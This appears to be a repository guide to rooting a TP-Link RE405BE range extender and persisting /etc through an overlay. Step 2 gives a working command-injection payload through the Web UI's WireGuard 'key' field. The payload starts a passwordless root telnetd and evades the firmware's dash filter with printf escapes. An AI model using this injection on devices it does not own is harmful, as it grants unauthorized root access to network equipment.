# Shell access and persistent `/etc` on the RE405BE

This is the fresh-unit procedure. It does **not** assume that dropbear is already
running or that `/etc` is already an overlay. The ASUS master at
`192.168.50.1` is read-only throughout this procedure. Commands that change
state run on the RE at `192.168.50.119` unless explicitly marked as host
commands.

The order is important:

1. Log in to the Web UI.
2. Start a temporary telnetd and verify a root shell.
3. Set the root password and enable/start dropbear.
4. Verify SSH before closing telnet.
5. Configure and verify the persistent `/tp_data/ovl` overlay on `/etc`.
6. Install the node with `scripts/deploy.sh`, then start and verify it.

## Prerequisites and limitations

- Use a trusted LAN. The temporary telnet service has no password and no
  encryption.
- The examples use `192.168.50.119`; replace it if the RE has a different
  address.
- Run host shell commands from the repository root. Node.js 18 or newer is
  needed for the `revr.js` helper (it uses the built-in `fetch`).
- The Web UI command injection used below is firmware-specific. The current
  laboratory firmware uses the WireGuard disconnect `key` as shell input.
  Recheck it after a firmware upgrade.
- `toor` is only the password of the laboratory RE used for these examples. It
  is not an RE405BE factory default. Never commit a real password or
  `tools/shell/state.json` to Git.
- The bootstrap script configures shell access and storage only. It does not
  install the application; `scripts/deploy.sh` remains the application
  installer.

Set the address once in a POSIX host shell:

```sh
export RE_HOST=192.168.50.119
```

## 1. Log in to the Web UI

Open `http://192.168.50.119` in a browser and log in with the RE's Web UI
credentials. Keep that logged-in tab open; the browser helper uses its session
and encryptor.

If the page does not load, fix network connectivity or the RE address before
continuing. If login fails, recover the Web UI credentials using TP-Link's
normal recovery procedure; there is no universal SSH password to try.

## 2. Start the temporary root telnetd

Choose either helper. Both start the same service on TCP port `2323`.

### Option A: paste `telnetd.js` in the logged-in browser

Open DevTools on the logged-in RE page, select **Console**, and paste the
complete contents of [`tools/shell/telnetd.js`](../tools/shell/telnetd.js).
Run it once. The expected console result is HTTP `200` with `success:true`
(the response is normally encrypted and the helper also attempts to decrypt
it).

The essential command sent to the firmware is:

```sh
telnetd -l /bin/sh -p 2323 -f /dev/null &
```

The current firmware changes literal `-` characters in the WireGuard `key`
to `+`. Therefore the helper regenerates each dash with the octal `printf`
escape. Do not replace the expression with an unescaped command-line flag:

```sh
$(telnetd $(printf "\055l") /bin/sh $(printf "\055p") 2323 $(printf "\055f") /dev/null &)
```

For example, `$(printf "\055l")` becomes `-l` on the RE, not `+l`.

### Option B: use the `revr.js` Node helper

On the host, copy the example state file and fill in `key`, `iv`, and `seq`
from the current logged-in Web UI session:

```sh
cp tools/shell/state.example.json tools/shell/state.json
RE_HOST=192.168.50.119 ./tools/shell/start-telnetd.sh
```

`start-telnetd.sh` is a small wrapper around `tools/shell/revr.js`. To invoke
`revr.js` directly instead, run:

```sh
RE_HOST=192.168.50.119 node tools/shell/revr.js \
  '/admin/vpnconn?form=config' \
  '{"operation":"disconnect","vpntype":"wireguard","key":"$(telnetd $(printf \"\\055l\") /bin/sh $(printf \"\\055p\") 2323 $(printf \"\\055f\") /dev/null &)"}'
```

The same dash-to-plus workaround is present in this JSON. The helper must be
run against a valid session; an old `state.json` or an expired Web UI token
can produce an HTTP error or `success:false`.

### Check for failure and stop the temporary service

If the browser reports a missing `window.encrypt` or token, return to the
logged-in RE page and run the helper there. If the request succeeds but port
2323 is closed, run the helper once more and check whether another telnetd is
already running.

Do not leave the temporary service running longer than necessary. From an RE
shell, stop it with:

```sh
kill "$(pidof telnetd)"
```

If `pidof telnetd` returns nothing, it is already stopped. Keep telnet running
until SSH has been verified in step 4.

## 3. Connect through telnet and verify root

On the host, connect to the temporary service:

```sh
nc "$RE_HOST" 2323
```

Run these commands in the resulting RE shell:

```sh
id
id -u
uname -m
cat /etc/openwrt_release
grep -F ' /tp_data ubifs ' /proc/mounts
grep -F ' /etc overlay ' /proc/mounts || true
```

The required result is `uid=0` (the `id -u` output must be `0`). `uname -m`
should identify the expected ARM64 target. The `/tp_data` line must show
`ubifs`; this is the persistent storage used by the overlay. A fresh unit may
show no `/etc overlay` line yet, which is expected.

If `id -u` is not `0`, stop and fix the shell access before changing anything.
If `/tp_data` is not mounted as UBIFS, do not create directories on another
filesystem and assume that they are persistent. If the `cat` command says the
release file is absent, record the firmware identification available in the
Web UI instead.

## 4. Set the root password and enable/start dropbear

Still in the RE shell, set the path explicitly because some images do not put
`/sbin` in `PATH`:

```sh
export PATH=/sbin:/usr/sbin:/bin:/usr/bin
passwd root
/etc/init.d/dropbear enable
if ! pidof dropbear >/dev/null 2>&1; then
    /etc/init.d/dropbear start
fi
pidof dropbear
ls -l /etc/rc.d/S*dropbear
```

`passwd root` is interactive. Use a new, private password; do not use the
Web UI password unless that is an intentional local choice. The `enable`
command creates the boot link, and `start` starts the service that is already
present on the RE. It is not necessary to install a package.

This RE's dropbear build uses `getpwnam`/`crypt`, not `getspnam`. `passwd` may
therefore update `/etc/shadow` while dropbear still reads `root:x` in
`/etc/passwd`. If that happens, mirror the hash into `/etc/passwd`:

```sh
root_hash=$(awk -F: '$1 == "root" { print $2 }' /etc/shadow)
sed -i "s|^root:x:|root:$root_hash:|" /etc/passwd
grep '^root:' /etc/passwd /etc/shadow
```

Do not close the working telnet session until `ssh root@<RE>` succeeds.

If `passwd` fails, remain in the telnet session and retry; do not close the
only working shell. If dropbear fails to start, inspect the existing service
and configuration without overwriting them:

```sh
ls -l /etc/dropbear /etc/config/dropbear
ps | grep '[d]ropbear'
logread -e dropbear 2>/dev/null || true
```

Check for missing host keys, an invalid existing port, or a full read-only
filesystem. The overlay is configured in the next step, so a temporary `/etc`
write failure at this point is not a reason to delete the stock configuration.

## 5. Verify SSH, then close telnet

From the host, open a new connection:

```sh
ssh -o HostKeyAlgorithms=+ssh-rsa \
    -o PubkeyAcceptedAlgorithms=+ssh-rsa \
    root@192.168.50.119
```

The `ssh-rsa` options are needed by older OpenSSH clients for the dropbear
host key used by this unit. Accept the host key only after checking its
fingerprint through a trusted channel. In the SSH session, verify:

```sh
id -u
uname -m
cat /etc/openwrt_release
```

For a non-interactive check, `sshpass` is optional:

```sh
SSHPASS='your-re-password' sshpass -e ssh \
  -o HostKeyAlgorithms=+ssh-rsa \
  -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.50.119 'id -u; uname -m; cat /etc/openwrt_release'
```

The expected `id -u` output is `0`. Windows PuTTY users can use:

```powershell
plink -batch -hostkey SHA256:vY3aYH7JPWcILttCW3yFV7aXzNAiUmHUx+RAtgW/aek -pw toor root@192.168.50.119
```

The fingerprint and `toor` above are examples for the current laboratory RE,
not universal values.

Only after SSH works, return to the telnet shell and stop the temporary
service:

```sh
kill "$(pidof telnetd)"
```

If SSH is refused, leave telnet running and repeat the dropbear checks in
step 4. If the root password is rejected, reset it with `passwd root` through
telnet and retry. Do not stop telnet until the SSH connection has been
verified.

## 6. Configure the persistent `/etc` overlay

The observed working model is:

```text
/tp_data/ovl /etc overlay rw,lowerdir=/etc,upperdir=/tp_data/ovl/etc/upper,workdir=/tp_data/ovl/etc/work
/tp_data is UBIFS and persistent
```

The UCI section is `fstab.etcovl` in `/etc/config/fstab`. Do not write the
`/etc/fstab` symlink directly; on this unit it points to `/tmp/fstab`.

### Run the bootstrap script

The script is intended to run on the RE after the telnet shell. After SSH is
working, the simplest transfer is from the host:

```sh
scp -O -o HostKeyAlgorithms=+ssh-rsa \
  -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  scripts/bootstrap-re.sh root@192.168.50.119:/tmp/bootstrap-re.sh
ssh -t -o HostKeyAlgorithms=+ssh-rsa \
  -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.50.119 'chmod 700 /tmp/bootstrap-re.sh && sh /tmp/bootstrap-re.sh'
```

The script prompts for the root password interactively. To avoid the prompt,
set an explicit variable in the RE command instead:

```sh
ssh -t -o HostKeyAlgorithms=+ssh-rsa \
  -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.50.119 'RE_ROOT_PASSWORD="your-re-password" sh /tmp/bootstrap-re.sh'
```

The password is visible in the command line and possibly the host shell
history in that form; use the interactive form when possible. To run the
script from the original telnet shell instead, copy the file with `cat >
/tmp/bootstrap-re.sh`, paste the complete file, press Ctrl-D, then run:

```sh
chmod 700 /tmp/bootstrap-re.sh
sh /tmp/bootstrap-re.sh
```

The script is idempotent and performs these actions:

1. Checks that `/tp_data` is a mounted UBIFS filesystem.
2. Sets the root password, using `RE_ROOT_PASSWORD` or interactive `passwd`.
3. Creates `/tp_data/ovl/etc/upper` and `/tp_data/ovl/etc/work`.
4. Creates `fstab.etcovl` with UCI only if it does not exist. It never
   replaces an existing section or the other stock `fstab` settings.
5. Enables and starts dropbear if it is not already running.
6. Mounts `/etc` only if an overlay is not already mounted, then verifies
   the source, lower/upper/work directories, and a real persistent write.

It does not overwrite an existing mount or install the application.

### Verify the overlay independently

On the RE, run:

```sh
export PATH=/sbin:/usr/sbin:/bin:/usr/bin
grep -F ' /tp_data ubifs ' /proc/mounts
grep -F ' /tp_data/ovl /etc overlay ' /proc/mounts
uci -q show fstab.etcovl
test -d /tp_data/ovl/etc/upper && test -d /tp_data/ovl/etc/work
probe=/etc/config/.overlay-write-check.$$
touch "$probe"
test -f "/tp_data/ovl/etc/upper/config/.overlay-write-check.$$"
rm -f "$probe"
```

The mount line must include `lowerdir=/etc`, `upperdir=/tp_data/ovl/etc/upper`,
and `workdir=/tp_data/ovl/etc/work`. The UCI section should show:

```text
fstab.etcovl=mount
fstab.etcovl.options='lowerdir=/etc,upperdir=/tp_data/ovl/etc/upper,workdir=/tp_data/ovl/etc/work'
fstab.etcovl.device='/tp_data/ovl'
fstab.etcovl.target='/etc'
fstab.etcovl.enabled='1'
fstab.etcovl.fstype='overlay'
```

If the script reports an existing but different option, it stops without
replacing it. Inspect the value before changing it manually. If the mount
command fails, check that `/tp_data` is mounted, the three directories exist,
and `/etc` is not already mounted. Do not delete the stock UCI file as a
first response.

For a persistence check, reboot the RE after SSH is working:

```sh
reboot
```

Reconnect over SSH and repeat the two `grep` commands and `uci -q show
fstab.etcovl`. A reboot is expected to disconnect the SSH session; it is not
a failure by itself.

### Overlay rollback

If this procedure created the overlay and it must be removed, first stop the
node and other processes that may be using `/etc`, then unmount it:

```sh
/etc/init.d/S97aimesh stop 2>/dev/null || true
umount /etc
```

If the UCI section was created by this procedure, remove it and commit:

```sh
uci delete fstab.etcovl
uci commit fstab
```

If it still appears after unmounting, repeat the delete and commit against the
lower `/etc` configuration. Do not delete an existing section that belonged
to the stock configuration. Remove `/tp_data/ovl/etc/upper` and `work` only
after checking that they contain no files needed by the unit. If `umount`
reports that `/etc` is busy, find the process using it before retrying; do
not force a second mount.

## 7. Install and verify the node

After the overlay is verified, follow [installation.md](installation.md) for
build and configuration. From the host, the required install and start
sequence is:

```sh
HOST=192.168.50.119 SSHPASS='your-re-password' ./scripts/deploy.sh
ssh -o HostKeyAlgorithms=+ssh-rsa \
  -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.50.119 '/etc/init.d/S97aimesh start'
ssh -o HostKeyAlgorithms=+ssh-rsa \
  -o PubkeyAcceptedAlgorithms=+ssh-rsa \
  root@192.168.50.119 '/etc/init.d/S97aimesh status; cat /tmp/s97.log; tail -n 80 /tmp/node.log'
```

`status` must report `running` and the logs should contain `starting node`.
If the node does not start, check `/tmp/s97.log` and `/tmp/node.log`; do not
assume that a successful file copy means the daemon is running.

To stop and remove the application, use the installation guide's rollback
commands. Removing the application does not remove the `/etc` overlay or
change dropbear.
